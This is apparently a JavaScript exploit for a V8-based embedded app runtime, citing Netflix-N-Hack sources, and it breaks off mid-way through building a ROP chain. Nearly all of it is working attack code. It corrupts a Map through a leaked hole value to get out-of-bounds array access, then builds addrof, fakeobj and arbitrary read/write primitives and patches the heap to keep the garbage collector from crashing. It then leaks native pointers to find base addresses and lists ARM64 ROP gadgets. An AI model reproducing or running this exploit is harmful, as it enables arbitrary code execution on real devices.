(async function() {

    if (window.__xs_loaded) {
        return;
    }
    window.__xs_loaded = true;

    document.body.innerHTML='';
    
    window.log = function lazyLog(msg) {
        var MAX  = 37;
        var COLS = 146;
        var FS   = window.innerHeight / MAX * 0.95;
    
        var pre = document.createElement('pre');
        Object.assign(pre.style, {
            position:  'fixed',
            top:       '0',
            left:      '0',
            right:     '0',
            bottom:    '0',
            margin:    '0',
            padding:   '8px',
            overflow:  'hidden',
            fontFamily:'monospace',
            fontSize:  FS + 'px',
            lineHeight:'1.0',
            background:'#000',
            color:     '#fff',
            whiteSpace:'pre',
        });
        document.body.appendChild(pre);
    
        var lines = [];
    
        function splitToRows(text) {
            if (!text) return ['\u00A0'];
            var rows = [], t = text;
            while (t.length > COLS) { rows.push(t.slice(0, COLS)); t = t.slice(COLS); }
            rows.push(t);
            return rows;
        }
    
        var tail = Promise.resolve();
    
        window.log = function log(msg) {
            tail = tail.then(function() {
                String(msg).split('\n').forEach(function(part) {
                    splitToRows(part).forEach(function(row) { lines.push(row); });
                });
                while (lines.length > MAX) lines.shift();
                pre.textContent = lines.join('\n');
                return new Promise(resolve => requestAnimationFrame(resolve));
            });
            return tail;
        };
    
        return window.log(msg);
    };
    
    function sleep(ms) {
        return new Promise(resolve => setTimeout(resolve, ms));
    }

    function toHex(num) {
        return '0x' + BigInt(num).toString(16).padStart(16, '0');
    }
    
    // https://github.com/NetflixNHack/Netflix-N-Hack/blob/main/inject.js
    // https://github.com/ufm42/Netflix-N-Hack/blob/main/inject.js
    // Pointer compression is disabled unfortunately
    await sleep(2000)
    const buf = new ArrayBuffer(8);
    const view = new DataView(buf);
    const ptr = {
        il2ih(value) {
            return value << 0x20n;
        },
        ih2il(value) {
            return value >> 0x20n;
        },
        ih(value) {
            return value & ~0xFFFFFFFFn;
        },
        il(value) {
            return value & 0xFFFFFFFFn;
        },
        itag(value) {
            return value | 1n;
        },
        iuntag(value) {
            return value & ~1n;
        },
        f2i(value) {
            view.setFloat64(0, value, true);
            return view.getBigUint64(0, true);
        },
        f2ih(value) {
            view.setFloat64(0, value, true);
            return BigInt(view.getUint32(4, true));
        },
        f2il(value) {
            view.setFloat64(0, value, true);
            return BigInt(view.getUint32(0, true));
        },
        i2f(value) {
            view.setBigUint64(0, value, true);
            return view.getFloat64(0, true);
        }
    }
    // #endregion
    
  // function make_hole() {
  //   function getargs() {
  //     return arguments;
  //   }
  //   let arr = getargs(1, 2, 3, 45)
  //   arr.a1 = 6.6
  //   let arrc = arr;
  //   a = 'a1';
  //   for (let i = 0; i < 816; i++) {
  //     arr[a] = 5.5;
  //     if (i == 805) {
  //       arr = [5, 6, 7];
  //       a = 5;
  //     }
  //     if (i == 810) {
  //       arr = arrc;
  //       a = 4;
  //     }
  //   }
  //   return arr[5];
  // }
    function make_hole () {
        let v1;
        function f0(v4) {
            v4(() => { }, v5 => {
                v1 = v5.errors;
            });
        }
        f0.resolve = function (v6) {
            return v6;
        };
        let v3 = {
            then(v7, v8) {
                v8();
            }
        };
        Promise.any.call(f0, [v3]);
        return v1[1];
    }
    const func = window.__commands__.coreTranslateCommandGroup.getHowLongAgoAsString;
    const zeroArray = [0];
    try {
        const stable_array = new Array(0x10000);

        let hole = make_hole();

        let string = "TEXT";

        func.callable.apply(func, zeroArray)

        let oob_arr_temp = null;
        let VICTIM_MARKERS, OOB2_MARKERS;
        let victim_arr, sentinel_obj, obj_arr, oob2;
        let double_template, template_biguint, template_obj_arr, string2;
        let map1 = null;
        for (let attempt = 0; attempt < 8 && oob_arr_temp === null; attempt++) {
            map1 = new Map();
            map1.set(1, 1);
            map1.set(hole, 1);

            map1.delete(hole);
            map1.delete(hole);
            map1.delete(1);

            if (map1.size !== -1) {
                continue;
            }

            map1.set(25, -1);
            if (map1.size !== 0) {
                continue;
            }

            let pad = new Array(1, 2, 3);
            let cand = new Array(1.1, 2.2, 3.3);
            VICTIM_MARKERS = [0x5252525111111111n, 0x5252525222222222n, 0x5252525333333333n, 0x5252525444444444n];
            victim_arr = new BigUint64Array(VICTIM_MARKERS);
            sentinel_obj = {};
            obj_arr = new Array(sentinel_obj, sentinel_obj, sentinel_obj, sentinel_obj);
            // cage_arr = new Int8Array(8);
            OOB2_MARKERS = [0x3f11111111111111n, 0x3f22222222222222n, 0x3f33333333333333n, 0x3f44444444444444n];
            oob2 = [ptr.i2f(OOB2_MARKERS[0]), ptr.i2f(OOB2_MARKERS[1]),
                    ptr.i2f(OOB2_MARKERS[2]), ptr.i2f(OOB2_MARKERS[3])];

            double_template = new Array(0x10);
            double_template.fill(3.14);
            template_biguint = new BigUint64Array(64);

            void template_biguint.buffer;
            template_obj_arr = [{},{}];
            string2 = "TEXT2";

            map1.set(cand, 0x200);
            if (cand.length === 512) {
                oob_arr_temp = cand;
            }
        }

        if (oob_arr_temp === null) {
            throw new Error("Failed to corrupt oob_arr_temp length");
        }

        oob_arr_temp.pwn = 1;

        if ((fr32(0) & 1n) !== 1n) {
            throw new Error("Unsupported corruption shape. Try again.");
        }

        const jsarr_addr = fr64(0) & ~1n;
        // await log("jsarr_addr: "+jsarr_addr.toString(16))
        {
            const pre_words = oob_arr_temp.length * 2;
            for (let i = 0; i + 7 < pre_words; i++) {
                if (fr64w(i) === OOB2_MARKERS[0] && fr64w(i + 2) === OOB2_MARKERS[1] &&
                    fr64w(i + 4) === OOB2_MARKERS[2] && fr64w(i + 6) === OOB2_MARKERS[3]) {
                    fw64w(4, fr64w(i - 4));
                    break;
                }
            }
            fw64w(6, 0x400n);
            fw64w(0, (jsarr_addr + 0x20n) | 1n);
        }

        function fr64(slot) { 
            return ptr.f2i(oob_arr_temp[slot]); 
        }
        
        function fw64(slot, value) { 
            oob_arr_temp[slot] = ptr.i2f(value); 
        }
        
        function fr32(word) {
            let v = fr64(word >> 1);
            return (word & 1) ? (v >> 32n) : (v & 0xffffffffn);
        }
        
        function fw32(word, value) {
            let slot = word >> 1;
            let cur = fr64(slot);
            let v = BigInt(value) & 0xffffffffn;
            if (word & 1) fw64(slot, (cur & 0xffffffffn) | (v << 32n));
            else fw64(slot, (cur & ~0xffffffffn) | v);
        }
        
        function fr64w(word) { 
            return fr32(word) | (fr32(word + 1) << 32n); 
        }
        
        function fw64w(word, value) {
            fw32(word, value & 0xffffffffn);
            fw32(word + 1, (value >> 32n) & 0xffffffffn);
        }
        
        const SCAN_MAX = 0x200;
        const scan_words = Math.min(oob_arr_temp.length, SCAN_MAX) * 2;

        let self_ptr = 0n, view_base = 0n;
        let obj_arr_elem0_word = -1;
        let victim_ext_word = -1, victim_base_word = -1;

        function scan_positions() {
            view_base = jsarr_addr + 0x30n;
            self_ptr = jsarr_addr | 1n;

            obj_arr_elem0_word = -1;
            for (let i = 0; i + 11 < scan_words; i++) {
                if ((fr64w(i) & 1n) !== 1n) continue;
                if (fr64w(i + 2) !== 8n) continue;
                let p0 = fr64w(i + 4);
                if (p0 === 0n || (p0 & 1n) !== 1n) continue;
                if (fr64w(i + 6) !== p0 || fr64w(i + 8) !== p0 || fr64w(i + 10) !== p0) continue;
                obj_arr[0] = oob_arr_temp;
                let probe = fr64w(i + 4);
                obj_arr[0] = sentinel_obj;
                if (probe !== self_ptr) continue;
                obj_arr_elem0_word = i + 4;
                break;
            }
            if (obj_arr_elem0_word < 0) {
                throw new Error("Failed to locate obj_arr elements. Try again.");
            }
            
            let addr_victim = addrof_unstable(victim_arr);
            let w_v = addr_to_word(addr_victim);

            if (fr32(w_v + 8) !== 0n || fr32(w_v + 9) !== 0n ||      // byte_offset == 0
                fr32(w_v + 10) !== 0x20n || fr32(w_v + 11) !== 0n ||   // byte_length == 0x20
                fr32(w_v + 12) !== 4n || fr32(w_v + 13) !== 0n) {      // length == 4
                throw new Error("Bad victim header. Try again.");
            }
            victim_ext_word = w_v + 14;
            victim_base_word = w_v + 16;
        }
        scan_positions();


        function addr_to_word(addr) {
            let w = (addr - view_base) >> 2n;
            if (w < 0n || w + 18n > BigInt(scan_words)) {
                throw new Error("Object outside the view. Try again.");
            }
            return Number(w);
        }
        
        let cage_base = 0n;
        // let addr_cage = addrof_unstable(cage_arr);
        // let w_c = addr_to_word(addr_cage);
        // if (fr32(w_c + 6) === 0x8n && fr32(w_c + 7) === 0n &&    // byte_length == 8
        //     fr32(w_c + 8) === 0x8n && fr32(w_c + 9) === 0n &&    // length == 8
        //     (fr32(w_c + 12) & 1n) === 1n) {                      // on-heap: base tagged
        //     let ext = fr64w(w_c + 10);
        //     if (ext !== 0n) cage_base = ext & ~0xffffffffn;
        // }
        
        // if (cage_base === 0n) {
        //     let oob2_addr = addrof_unstable(oob2);
        //     let w_o2 = addr_to_word(oob2_addr);
        //     let oob2_fda = fr32(w_o2 + 2) - 1n;  // oob2's elements (compressed, untagged)
        //     let page_start = oob2_fda & ~0x3ffffn;  // kPageSizeBits == 18
        //     fw32(w_o2 + 2, ((page_start + 0x18n) & 0xffffffffn) | 1n);
        //     let area_end = ptr.f2i(oob2[0]);
        //     fw32(w_o2 + 2, (oob2_fda & 0xffffffffn) | 1n);
        //     let area_end_low = area_end & 0xffffffffn;
        //     if (area_end_low <= page_start || area_end_low - page_start > 0x40000n) {
        //         throw new Error("Bad page header. Try again.");
        //     }
        //     cage_base = area_end & ~0xffffffffn;
        // }
        // if (cage_base === 0n) {
        //     throw new Error("Failed to recover cage base. Try again.");
        // }
        function addrof_unstable(obj) {
            obj_arr[0] = obj;
            return fr64w(obj_arr_elem0_word) - 1n;
        }
        
        function create_fakeobj_unstable(addr) {
            let original_val = fr64w(obj_arr_elem0_word);
            fw64w(obj_arr_elem0_word, (addr + 1n));
            const fake_obj = obj_arr[0];
            fw64w(obj_arr_elem0_word, original_val);
            return fake_obj;
        }
        
        function read64_unstable(addr) {
            const orig_ext = fr64w(victim_ext_word);
            const orig_base = fr64w(victim_base_word);
        
            fw64w(victim_ext_word,  addr);
            fw64w(victim_base_word, 0n);
            const val = victim_arr[0];


            if (val == 0x5252525111111111n) {
                throw new Error("Read failed: got sentinel value.");
            }
        
            fw64w(victim_ext_word, orig_ext);
            fw64w(victim_base_word, orig_base);
        
            return val;
        }
        
        function write64_unstable(addr, value) {
            const orig_ext = fr64w(victim_ext_word);
            const orig_base = fr64w(victim_base_word);
        
            fw64w(victim_ext_word, addr);
            fw64w(victim_base_word, 0n);
        
            victim_arr[0] = value;
        
            fw64w(victim_ext_word, orig_ext);
            fw64w(victim_base_word, orig_base);
        }

        function read32_unstable(addr){
            let read = read64_unstable(addr);
            return read & 0xffffffffn;
        }

        function write32_unstable(addr, value) {
            let read = read64_unstable(addr);
            let new_value = (read & ~0xffffffffn) | (BigInt(value) & 0xffffffffn);
            write64_unstable(addr, new_value);
        }      
        
        let addr_string = addrof_unstable(string) + 16n;
        // if (addr_string < 0n || addr_string > 0x40000000n) {
        //     throw new Error("addrof out of range. Try again.");
        // }
        // await log("ext: " + toHex(fr64w(victim_ext_word)) + ", base: " + toHex(fr64w(victim_base_word)));

        let string_value = read32_unstable(addr_string);
        if (BigInt(string_value) !== 0x54584554n) {
            throw new Error("Could not create unstable primitives. Try again.");
        }

        // await log("Got unstable rw primitive");
        
        /***** Start of Stable Primitives based on fake obj *****/
        // let top32b_heap = cage_base >> 32n;
        // await log("Base heap address: " + toHex(cage_base));
        // await log("Top 32bits heap address: " + toHex(top32b_heap));
        
        // Get FixedDoubleArray map from a template (allocated before the freeze)
        // await log("ext: " + toHex(fr64w(victim_ext_word)) + ", base: " + toHex(fr64w(victim_base_word)));
        const double_template_addr = addrof_unstable(double_template);
        const double_elements_addr = read64_unstable(double_template_addr + 0x10n) - 1n;
        const fixed_double_array_map = read64_unstable(double_elements_addr + 0x00n);
        // await log("ext: " + toHex(fr64w(victim_ext_word)) + ", base: " + toHex(fr64w(victim_base_word)));
        // await log('Double template @ ' + toHex(double_template_addr) + "..." + toHex(double_elements_addr) + "." + toHex(fixed_double_array_map));
        // Get stable_array addresses
        const stable_array_addr = addrof_unstable(stable_array);
        const stable_elements_addr = read64_unstable(stable_array_addr + 0x10n) - 1n;
    
        // await log('Large Object Space @ ' + toHex(stable_elements_addr) + "..." + toHex(stable_array_addr));
    
        // Transform elements to FixedDoubleArray
        // This makes GC happy later
        write64_unstable(stable_elements_addr + 0x00n, fixed_double_array_map);
    
        // await log('Converted stable_array to double array');
    
        for (let i = 0; i < stable_array.length; i++) {
            stable_array[i] = 0;
        }
    
        // await log("Reserved space filled with 0s");
        
        // Get templates for stable primitives (allocated before the freeze)
    
        /***** Template for BigUint64Array *****/
        const template_biguint_addr = addrof_unstable(template_biguint);
        const biguint_map =      read64_unstable(template_biguint_addr + 0x00n);
        const biguint_props =    read64_unstable(template_biguint_addr + 0x08n);
        const biguint_elements = read64_unstable(template_biguint_addr + 0x10n) - 1n;
        const biguint_buffer =   read64_unstable(template_biguint_addr + 0x18n) - 1n;
    
        const biguint_elem_map = read64_unstable(biguint_elements + 0x00n);
        const biguint_elem_len = read64_unstable(biguint_elements + 0x08n);
    
    
        /***** Template for Object Array *****/
        const template_obj_arr_addr = addrof_unstable(template_obj_arr);
        const obj_arr_map =      read64_unstable(template_obj_arr_addr + 0x00n);
        const obj_arr_props =    read64_unstable(template_obj_arr_addr + 0x08n);
        const obj_arr_elements = read64_unstable(template_obj_arr_addr + 0x10n) - 1n;
        const obj_arr_len =      read64_unstable(template_obj_arr_addr + 0x18n);
    
        const obj_arr_elem_map = read64_unstable(obj_arr_elements + 0x00n);
        const obj_arr_elem_len = read64_unstable(obj_arr_elements + 0x08n);
    
    
        function stamp_fake_buffer(fake_buffer) {
            for (let off = 0n; off < 0x40n; off += 4n) {
                write32_unstable(fake_buffer + off, read32_unstable(biguint_buffer + off));
            }
            write64_unstable(fake_buffer + 0x30n, 0n);  // extension := null
        }

        const base = stable_elements_addr + 0x100n;
        
        // Inside fake_rw_data: fake Array's elements (at the beginning)
        const fake_rw_obj =             base + 0x0000n;
        const fake_rw_obj_buffer =      base + 0x0050n;
        const fake_rw_obj_elements =    base + 0x1000n;
    
        const fake_bui64_arr_obj =      base + 0x0100n;
        const fake_bui64_arr_buffer =   base + 0x0150n;
        const fake_bui64_arr_elements = base + 0x1100n;
    
        const fake_obj_arr_obj =        base + 0x0200n;
        const fake_obj_arr_elements =   base + 0x0250n;
    
        const fake_fgn =                base + 0x1200n; // No need of fake obj
        const fake_rop_return =         base + 0x1250n; // No need of fake obj
        const fake_chi =                base + 0x1300n; // No need of fake obj
        
        const fake_rop_arr_obj =        base + 0x3000n;
        const fake_rop_arr_buffer =     base + 0x3200n;
        const fake_rop_arr_elements =   base + 0x3100n;

        stamp_fake_buffer(fake_rw_obj_buffer);
        
        write64_unstable(fake_rw_obj_elements + 0x00n, biguint_elem_map);
        write64_unstable(fake_rw_obj_elements + 0x08n, biguint_elem_len);  // Fake size in bytes
        
        write64_unstable(fake_rw_obj + 0x00n, biguint_map);
        write64_unstable(fake_rw_obj + 0x08n, biguint_props);
        write64_unstable(fake_rw_obj + 0x10n, fake_rw_obj_elements + 1n);
        write64_unstable(fake_rw_obj + 0x18n, fake_rw_obj_buffer + 1n);
        write64_unstable(fake_rw_obj + 0x28n, 0x8000n);      // Fake size in bytes
        write64_unstable(fake_rw_obj + 0x30n, 0x1000n);      // Fake size in elements
        write64_unstable(fake_rw_obj + 0x38n, fake_rw_obj_buffer + 16n*4n);  // external_pointer lower 32b
        // write64_unstable(fake_rw_obj + 0x34n, top32b_heap);  // external_pointer upper 32b
        write64_unstable(fake_rw_obj + 0x40n, 0n);  // base_pointer lower 32b
        // write64_unstable(fake_rw_obj + 0x48n, 0n);  // base_pointer upper 32b
        
        
        stamp_fake_buffer(fake_bui64_arr_buffer);
        
        write64_unstable(fake_bui64_arr_elements + 0x00n, biguint_elem_map);
        write64_unstable(fake_bui64_arr_elements + 0x08n, biguint_elem_len);  // Fake size in bytes
        
        write64_unstable(fake_bui64_arr_obj + 0x00n, biguint_map);
        write64_unstable(fake_bui64_arr_obj + 0x08n, biguint_props);
        write64_unstable(fake_bui64_arr_obj + 0x10n, fake_bui64_arr_elements + 1n);
        write64_unstable(fake_bui64_arr_obj + 0x18n, fake_bui64_arr_buffer + 1n);
        write64_unstable(fake_bui64_arr_obj + 0x28n, 0x40n);      // Fake size in bytes
        write64_unstable(fake_bui64_arr_obj + 0x30n, 0x08n);      // Fake size in elements
        write64_unstable(fake_bui64_arr_obj + 0x38n, fake_bui64_arr_buffer + 16n*4n);  // external_pointer lower 32b
        // write64_unstable(fake_bui64_arr_obj + 0x34n, top32b_heap);  // external_pointer upper 32b
        write64_unstable(fake_bui64_arr_obj + 0x40n, 0n);  // base_pointer lower 32b
        // write64_unstable(fake_bui64_arr_obj + 0x48n, 0n);  // base_pointer upper 32b
        
        
        write64_unstable(fake_obj_arr_obj + 0x00n, obj_arr_map);
        write64_unstable(fake_obj_arr_obj + 0x08n, obj_arr_props);
        write64_unstable(fake_obj_arr_obj + 0x10n, fake_obj_arr_elements+1n);
        write64_unstable(fake_obj_arr_obj + 0x18n, obj_arr_len);      // byte_length lower 32b
        
        write64_unstable(fake_obj_arr_elements + 0x00n, obj_arr_elem_map);
        write64_unstable(fake_obj_arr_elements + 0x08n, obj_arr_elem_len);  // size in bytes << 1
        
        stamp_fake_buffer(fake_rop_arr_buffer);
        
        write64_unstable(fake_rop_arr_elements + 0x00n, biguint_elem_map);
        write64_unstable(fake_rop_arr_elements + 0x08n, biguint_elem_len);  // Fake size in bytes
        
        write64_unstable(fake_rop_arr_obj + 0x00n, biguint_map);
        write64_unstable(fake_rop_arr_obj + 0x08n, biguint_props);
        write64_unstable(fake_rop_arr_obj + 0x10n, fake_rop_arr_elements + 1n);
        write64_unstable(fake_rop_arr_obj + 0x18n, fake_rop_arr_buffer + 1n);
        write64_unstable(fake_rop_arr_obj + 0x28n, 0x8000n);      // Fake size in bytes
        write64_unstable(fake_rop_arr_obj + 0x30n, 0x1000n);      // Fake size in elements
        write64_unstable(fake_rop_arr_obj + 0x38n, fake_rop_arr_buffer + 16n*4n);  // external_pointer lower 32b
        // write32_unstable(fake_rop_arr_obj + 0x2Cn, top32b_heap);  // external_pointer upper 32b
        write64_unstable(fake_rop_arr_obj + 0x40n, 0n);  // base_pointer lower 32b
        // write32_unstable(fake_rop_arr_obj + 0x44n, 0n);  // base_pointer upper 32b
        
        // Materialize fake objects
        const fake_rw = create_fakeobj_unstable(fake_rw_obj);
        // let fake_rw_addr = addrof_unstable(fake_rw);
        
        const fake_victim = create_fakeobj_unstable(fake_bui64_arr_obj);
        // let fake_victim_addr = addrof_unstable(fake_victim);
        
        const fake_obj_arr = create_fakeobj_unstable(fake_obj_arr_obj);
        // let fake_obj_arr_addr = addrof_unstable(fake_obj_arr);
        
        const fake_rop = create_fakeobj_unstable(fake_rop_arr_obj);
        // let fake_rop_addr = addrof_unstable(fake_rop);
        
        // await log("This is the addr of fake_rw materialized : " + toHex(fake_rw_addr));
        // await log("This is the addr of fake_victim materialized : " + toHex(fake_victim_addr));
        // await log("This is the addr of fake_obj_arr materialized : " + toHex(fake_obj_arr_addr));
        // await log("This is the addr of fake_rop materialized : " + toHex(fake_rop_addr));
        // Now we have OOB, Victim and Obj to make stable primitives
        
        function addrof_compressed(obj) {
            fake_obj_arr[0] = obj;
            let ret = (fake_rw[59] & 0xffffffffn) - 1n;
            fake_obj_arr[0] = 0;
            return ret;
        }

        function read64_compressed(addr) {
            let addr_32 = addr & 0xffffffffn; // Just in case
            let original_value = fake_rw[21];
            fake_rw[21] = cage_base + addr_32; // external_ptr of buffer
            let read_value = fake_victim[0];
            fake_rw[21] = original_value;
            return read_value;
        }

        function write64_compressed(addr, value) {
            let addr_32 = addr & 0xffffffffn; // Just in case
            let original_value = fake_rw[21];
            fake_rw[21] = cage_base + addr_32; // external_ptr of buffer
            fake_victim[0] = value;
            fake_rw[21] = original_value;
        }

        function read32_compressed(addr){
            let read = read64_compressed(addr);
            return  read & 0xffffffffn;
        }

        function write32_compressed(addr, value) {
            let read = read64_compressed(addr);
            let new_value = (read & ~0xffffffffn) | (BigInt(value) & 0xffffffffn);
            write64_compressed(addr, new_value);
        }

        function read16_compressed(addr){
            let read = read64_compressed(addr);
            return  read & 0xffffn;
        }

        function write16_compressed(addr, value) {
            let read = read64_compressed(addr);
            let new_value = (read & ~0xffffn) | (BigInt(value) & 0xffffn);
            write64_compressed(addr, new_value);
        }

        function read8_compressed(addr){
            let read = read64_compressed(addr);
            return  read & 0xffn;
        }

        function write8_compressed(addr, value) {
            let read = read64_compressed(addr);
            let new_value = (read & ~0xffn) | (BigInt(value) & 0xffn);
            write64_compressed(addr, new_value);
        }
        
        function addrof(obj) {
            fake_obj_arr[0] = obj;
            let ret = fake_rw[58] - 1n;
            fake_obj_arr[0] = 0;
            return ret;
        }

        function read64(addr) {
            let original_value = fake_rw[21];
            fake_rw[21] = addr;
            let read_value = fake_victim[0];
            fake_rw[21] = original_value;
            return read_value;
        }

        function write64(addr, value) {
            let original_value = fake_rw[21];
            fake_rw[21] = addr;
            fake_victim[0] = value;
            fake_rw[21] = original_value;
        }

        function read32(addr){
            let read = read64(addr);
            return read & 0xffffffffn;
        }

        function write32(addr, value) {
            let read = read64(addr);
            let new_value = (read & ~0xffffffffn) | (BigInt(value) & 0xffffffffn);
            write64(addr, new_value);
        }

        function read16(addr){
            let read = read64(addr);
            return  read & 0xffffn;
        }

        function write16(addr, value) {
            let read = read64(addr);
            let new_value = (read & ~0xffffn) | (BigInt(value) & 0xffffn);
            write64(addr, new_value);
        }

        function read8(addr){
            let read = read64(addr);
            return  read & 0xffn;
        }

        function write8(addr, value) {
            let read = read64(addr);
            let new_value = (read & ~0xffn) | (BigInt(value) & 0xffn);
            write64(addr, new_value);
        }

        let addr_string2 = addrof(string2) + 16n;
        let string2_value = read32(addr_string2);
        if (BigInt(string2_value) !== 0x54584554n) {
            throw new Error("Could not create stable primitives. Try again.");
        }
        // ---- Heal BEFORE any await (each await is a GC window) ------------
        // cand's JSArray header: repoint elements at a real donor store and
        // shrink length to match (64-bit slots: elements +0x10, length +0x18).
        let donor = [0.0, 0.0];
        const donor_addr = addrof(donor);
        write64(jsarr_addr + 16n, read64(donor_addr + 16n));
        write64(jsarr_addr + 24n, read64(donor_addr + 24n));
                // CRITICAL: the abandoned original store at jsarr_addr+0x20 still has
        // its OWN length field (jsarr_addr+0x28) set to Smi 512 by the setup
        // block. Even though cand no longer points at it, the GC sweeper reads
        // that header, computes size 0x1010, and swallows every following
        // object (VICTIM_MARKERS, victim_arr, obj_arr, oob2, ...) into the dead
        // store's range, freeing them while live references remain. Restore
        // its real length (3 doubles -> Smi 6) so the iterator advances correctly.
        write64(jsarr_addr + 0x28n, 6n);
        // Neutralize the corrupted map table.
        const clean_map   = new Map();
        const clean_table = read64(addrof(clean_map) + 0x18n);
        write64(addrof(map1) + 0x18n, clean_table);
        
        await log("Got stable rw primitive");

        function get_backing_store(typed_array) {
            const obj_addr = addrof(typed_array);
            const external = read64(obj_addr + 0x38n);
            const base = read64(obj_addr + 0x40n);
            return base + external;
        }        
        
        function read_buffer(addr, len) {
            const buffer = new Uint8Array(Number(len));
            for (let i = 0; i < len; i++) {
                buffer[i] = Number(read8(addr + BigInt(i)));
            }
            return buffer;
        }
        
        function write_buffer(addr, buffer) {
            for (let i = 0; i < buffer.length; i++) {
                write8(addr + BigInt(i), buffer[i]);
            }
        }

        function text_encode(str) {
            const utf8_str = unescape(encodeURIComponent(str));
            const bytes = new Uint8Array(utf8_str.length);
            for (let i = 0; i < utf8_str.length; i++) {
                bytes[i] = utf8_str.charCodeAt(i);
            }
            return bytes;
        }

        // Write UTF-8 string to existing buffer
        function write_string(addr, str) {
            const bytes = text_encode(str);
            
            for (let i = 0; i < bytes.length; i++) {
                write8(addr + BigInt(i), bytes[i]);
            }
            
            write8(addr + BigInt(bytes.length), 0);
        }
        
        function bytes_to_string(bytes) {
            let binary = "";
            for (let i = 0; i < bytes.length; i++) {
                binary += String.fromCharCode(bytes[i]);
            }
            return decodeURIComponent(escape(binary));
        }
        
        function read_null_terminated_string(addr) {
            let all_bytes = [];
            
            while (true) {
                const chunk = read_buffer(addr, 0x8);
                if (!chunk || chunk.length === 0) break;
                
                let null_pos = -1;
                for (let i = 0; i < chunk.length; i++) {
                    if (chunk[i] === 0) {
                        null_pos = i;
                        break;
                    }
                }
                
                if (null_pos >= 0) {
                    for (let i = 0; i < null_pos; i++) all_bytes.push(chunk[i]);
                    break;
                }
                
                for (let i = 0; i < chunk.length; i++) all_bytes.push(chunk[i]);
                addr = addr + BigInt(chunk.length);
            }
            
            return bytes_to_string(all_bytes);
        }

        // JSFunction object for window.v8Version (custom native callback)
        const winv8_addr = addrof(func.callable);
        // SharedFunctionInfo — shared metadata for the function
        // JSFunction+0x0C = shared_function_info field
        const sfi_addr = read64(winv8_addr + 0x18n) - 1n;
        // FunctionTemplateInfo — the C++ template that created this function
        // SharedFunctionInfo+0x04 = function_data field (kFunctionDataOffset)
        const fti_addr = read64(sfi_addr + 0x08n) - 1n;
        // CallHandlerInfo — holds the actual native callback information
        // FunctionTemplateInfo+0x18 = call_code field
        const chi_addr = read64(fti_addr + 0x30n) - 1n;
        // Foreign — V8 wrapper object around a raw C++ pointer
        // CallHandlerInfo+0x04 = callback field (first field after map)
        const fgn_addr = read64(chi_addr + 0x08n) - 1n;
        // Executable address — raw 64-bit C++ function pointer (sub_1AF7FF0)
        // Foreign+0x04 = foreign_address field (kForeignAddressOffset=4, untagged ExternalPointer)
        const exe_addr = read64(fgn_addr + 0x08n);
        await log("possible exe address: " + toHex(exe_addr));
        
        
        
        const main_base = exe_addr - 0x7573d0n; // sub_1AF7FA0
        const F_calloc = main_base + 0x105c3270n;
        const F_free = main_base + 0x105c3250n;
        await log("main_base : " + toHex(main_base));
        
        const memcpy_addr = read64(main_base + 0x1590cac8n);
        await log("memcpy_addr : " + toHex(memcpy_addr));
        
        const sdk_base = memcpy_addr - 0x583770n;
        await log("sdk_base : " + toHex(sdk_base));        
        
        // x19 = FCA object*    
        // x20 = Isolate*       
        // x21 = fake_chi_full | 1   
        // x22 = gadget addr
        // x23 = caller's x23   
        // x24 = caller's x24   
        // x30 = 0x2450084
        
        const rop_chain_addr = get_backing_store(fake_rop) + 0x4008n; // align 0x10
        await log("rop_chain @ " + toHex(rop_chain_addr));
        
        const fake_chi_full = fake_chi;
        await log("fake_chi_full @ " + toHex(fake_chi_full));
        const fake_rop_return_full =  fake_rop_return;
        const rop_epilogue = main_base + 0xb4b5c4n;
        
        // 0x0000000002575f6c : ldr x8, [x21, #0xf20] ; mov x1, xzr ; ldr x0, [x21, #0x12a8] ; ldr x2, [x21, #0xf28] ; blr x8
        const gadget1 = main_base + 0x0000000002575f6cn;

        // 0x0000000000ae4478 : ldp x0, x8, [x21, #0x68] ; mov x1, sp ; blr x8
        // 0x00000000046463c4 : str x1, [x21, #0x20] ; ldr x8, [x0] ; ldr x8, [x8, #0x18] ; blr x8
        // NOTE: the original gadget3 (0x31896cc) stores at [x21,#0x10]. With
        // compression OFF the CallHandlerInfo is 0x20 bytes (js_callback+0x10,
        // data+0x18), so that store corrupts the fake CHI with the sp value.
        // This variant stores at +0x20, past the CHI, into free scratch space.

        const gadget2 = main_base + 0x0000000000ae4478n;
        const gadget3 = main_base + 0x00000000046463c4n;
        
        // x19 leak -
        // 0x0000000006684ef4 : str x19, [x21, #0x68] ; ldr x8, [x0] ; ldr x8, [x8, #0x18] ; mov x1, x19 ; blr x8
        const gadget4 = main_base + 0x0000000006684ef4n; 
        
        // x20 leak -
        // 0x000000000d6d7454 : ldr x8, [x0] ; str x20, [x21, #0x50] ; mov x1, x20 ; ldr x8, [x8, #0x18] ; blr x8
        const gadget5 = main_base + 0x000000000d6d7454n;

        // sp pivot -

        // 0x000000000eb7c728 : ldr x8, [x27] ; ldr x19, [x21, #0x58] ; ldr x8, [x8, #0x10] ; mov x0, x27 ; mov w1, #0x40 ; blr x8
        // 0x00000000022fca78 : mov x29, x0 ; ldr x8, [x8, #0x70] ; mov x1, x26 ; blr x8
        // 0x00000000014c4020 : mov sp, x29 ; ldp x29, x30, [sp], #0x10 ; ret
        // 0x00000000022fca74 : ldr x8, [x0] ; mov x29, x0 ; ldr x8, [x8, #0x70] ; mov x1, x26 ; blr x8
        // 0x00000000014c4020 : mov sp, x29 ; ldp x29, x30, [sp], #0x10 ; ret
        // 0x00000000000058c0 : ldp x29, x30, [sp], #0x10 ; ret
        const gadget6 = main_base + 0x00000000022fca74n;
        const gadget7 = main_base + 0x00000000014c4020n;
        const gadget8 = main_base + 0x00000000000058c0n;

        // args -
        // 0x00000000014c4014 :                              ldp x2, x3, [sp, #0x10] ; ldp x0, x1, [sp], #0x20 ; ldp x4, x5, [sp], #0x10 ; mov sp, x29 ; ldp x29, x30, [sp], #0x10 ; ret
        const gadget10 = main_base + 0x00000000014c4014n; // ldp x2, x3, [sp, #0x10] ; ldp x0, x1, [sp], #0x20 ; ldp x4, x5, [sp], #0x10 ; mov sp, x29 ; ldp x29, x30, [sp], #0x10 ; ret  ; 

        // register backup -
        // 0x00000002302df0 : sub sp, sp, #0x110 ; stp x29, x30, [sp, #0xb0] ; stp x27, x28, [sp, #0xc0] ; stp x26, x25, [sp, #0xd0] ; stp x24, x23, [sp, #0xe0] ; stp x22, x21, [sp, #0xf0] ; stp x20, x19, [sp, #0x100] ; ldr x8, [x0] ; mov x19, x0 ; ldr x8, [x8, #0x98] ; blr x8
        // 0x00000000013732e8 : add sp, sp, #0x3e0 ; ldp x29, x30, [sp], #0x10 ; ret

        const gadget19 = main_base + 0x00000002302df0n; 
        const gadget20 = main_base + 0x00000000013732e8n; 
        
        // function set
